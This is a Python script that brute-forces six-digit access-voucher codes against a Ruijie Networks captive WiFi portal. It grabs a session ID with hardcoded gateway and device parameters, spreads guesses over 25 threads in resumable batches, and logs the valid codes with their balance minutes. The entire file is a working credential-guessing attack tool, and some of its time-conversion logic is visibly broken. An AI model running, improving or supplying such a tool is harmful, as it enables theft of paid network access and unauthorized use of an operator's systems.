#!/usr/bin/env python3
import requests
import threading
import time
import json
import random
import re

from queue import Queue
from pathlib import Path
from urllib.parse import urlparse, parse_qs

# === Configuration ===
BATCH_SIZE    = 1000
NUM_THREADS   = 25
PAUSE_SECONDS = 20

TRIED_FILE    = "tried_codes_termux.txt"
VALID_FILE    = "valid_codes_termux.txt"
RESUME_FILE   = "resume.json"

JOB_QUEUE     = Queue()
LOCK          = threading.Lock()
STOP_EVENT    = threading.Event()

TOTAL_TESTED  = 0
START_TIME    = time.time()

# === Helper functions ===

def get_session_id(
    base_url="https://portal-as.ruijienetworks.com/api/auth/wifidog",
    params=None,
    timeout=5
):
    if params is None:
        params = {
            "stage": "portal",
            "gw_id": "105f026ee036",
            "gw_sn": "H1TA0MA002225",
            "gw_address": "192.168.60.1",
            "gw_port": "2060",
            "ip": "192.168.60.91",
            "mac": "0a:ae:ab:32:25:59",
            "slot_num": "10",
            "nasip": "192.168.1.238",
            "ssid": "VLAN60",
            "ustate": "0",
            "mac_req": "1",
            "url": "http://neverssl.com/",
            "chap_id": r"\113",
            "chap_challenge": r"\147\376\161\065\307\275\375\130\003\373\360\201\223\357\120\223"
        }

    try:
        resp = requests.get(base_url, params=params, allow_redirects=False, timeout=timeout)
        if resp.status_code == 302:
            loc = resp.headers.get("Location", "")
            parsed = urlparse(loc)
            sid = parse_qs(parsed.query).get("sessionId", [None])[0]
            return sid
        print(f"[!] Unexpected status: {resp.status_code}")
    except requests.RequestException as e:
        print(f"[!] get_session_id failed: {e}")
    return None

def input_session_id():
    text = input("[?] Enter session ID or URL: ").strip()
    if len(text) == 32:
        return text
    match = re.search(r"sessionId=([A-Za-z0-9]+)", text)
    return match.group(1) if match else None

def load_set(fname):
    p = Path(fname)
    if p.exists():
        return set(p.read_text().splitlines())
    return set()

def append_line(fname, code):
    with LOCK, open(fname, "a") as f:
        f.write(code + "\n")

def log_valid_code(code, f_name):
    try:
        file_name = f"{f_name}_valid_codes.txt"
        with open(file_name, 'a') as f:
            f.write(str(code) + '\n')
            
    except (ValueError, TypeError):
        # Fallback for completely invalid minutes
        with open(TRIED_FILE, 'a') as f:
            f.write(str(code) + '\n')

        

def load_resume():
    p = Path(RESUME_FILE)
    return json.loads(p.read_text()).get("tested", 0) if p.exists() else 0

def save_resume(tested):
    with open(RESUME_FILE, "w") as f:
        json.dump({"tested": tested}, f)

def get_balance_minutes(session_id):
    BALANCE_API = "https://portal-as.ruijienetworks.com/api/macc2/balance/getBalance/"
    try:
        resp = requests.get(BALANCE_API + session_id, timeout=5)
        resp.raise_for_status()
        data = resp.json()
        return data.get("result", {}).get("totalMinutes")
    except requests.RequestException as e:
        print(f"[!] get_balance failed: {e}")
    return None

# === Worker Thread ===

def worker(session_id, headers):
    global TOTAL_TESTED
    while not JOB_QUEUE.empty() and not STOP_EVENT.is_set():
        code = JOB_QUEUE.get()
        payload = {"accessCode": code, "sessionId": session_id, "apiVersion": 1}

        try:
            resp = requests.post(
                "http://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US",
                headers=headers,
                json=payload,
                timeout=5
            )
            data = resp.json()
            success = data.get("success", False)
            msg = data.get("message", "").lower()
            with LOCK:
                TOTAL_TESTED += 1

            if "session" in msg:
                print("[!] Session expired or invalid")
                STOP_EVENT.set()

            if success:
                mins = get_balance_minutes(session_id) or 0
                hours = mins // 60 if mins >= 60 else mins
                days = hours // 60 if hours >= 23 else hours
                if mins < 60:
                    time = str(mins) + '_mins'
                if hours < 23:
                    time = str(int(hours)) + '_hours'
                if 1 >= days >= 30:
                    time = str(days) + '_days'
                print(f"[+] VALID {code} → {time}")
                #append_line(VALID_FILE, code)
                log_valid_code(code, time)
            else:
                append_line(TRIED_FILE, code)

        except Exception as e:
            print(f"[!] Error {code}: {e}")
        finally:
            JOB_QUEUE.task_done()

# === Batch & Progress ===

def prepare_batch(tried, valid):
    all_codes = [f"{i:06d}" for i in range(1_000_000)]
    random.shuffle(all_codes)
    count = 0
    for code in all_codes:
        if code not in tried and code not in valid:
            JOB_QUEUE.put(code)
            count += 1
            if count >= BATCH_SIZE:
                break

def print_progress(batch, tried, valid):
    elapsed = time.time() - START_TIME
    rate = TOTAL_TESTED / elapsed if elapsed else 0
    remaining = 1_000_000 - len(tried | valid)
    eta = remaining / rate if rate else 0
    print(f"\n[#] Batch {batch} done | Tested: {TOTAL_TESTED} | {rate:.1f}/s | ETA: {eta/60:.2f}m | Valid: {len(valid)}\n")

# === Main ===

def main():
    # load saved state
    tried = load_set(TRIED_FILE)
    valid = load_set(VALID_FILE)
    resume_count = load_resume()

    # get or input session
    sid = get_session_id() or input_session_id()
    if not sid:
        print("[!] No session ID, exiting")
        return

    headers = {
        "Content-Type": "application/json",
        "Origin": "http://portal-as.ruijienetworks.com",
        "Referer": f"http://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html?sessionId={sid}"
    }

    batch = 1
    while not STOP_EVENT.is_set() and len(tried | valid) < 1_000_000:
        print(f"[*] Started batch {batch}.")
        prepare_batch(tried, valid)
        print(f"[*] Cracking the portal...")

        threads = []
        for _ in range(NUM_THREADS):
            t = threading.Thread(target=worker, args=(sid, headers), daemon=True)
            t.start()
            threads.append(t)

        JOB_QUEUE.join()
        for t in threads:
            t.join()

        save_resume(resume_count + TOTAL_TESTED)
        print_progress(batch, tried, valid)

        if not STOP_EVENT.is_set():
            print(f"[*] Sleeping {PAUSE_SECONDS}s\n")
            time.sleep(PAUSE_SECONDS)

        batch += 1

    print("[✓] All done")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("[*] GoodBye!")
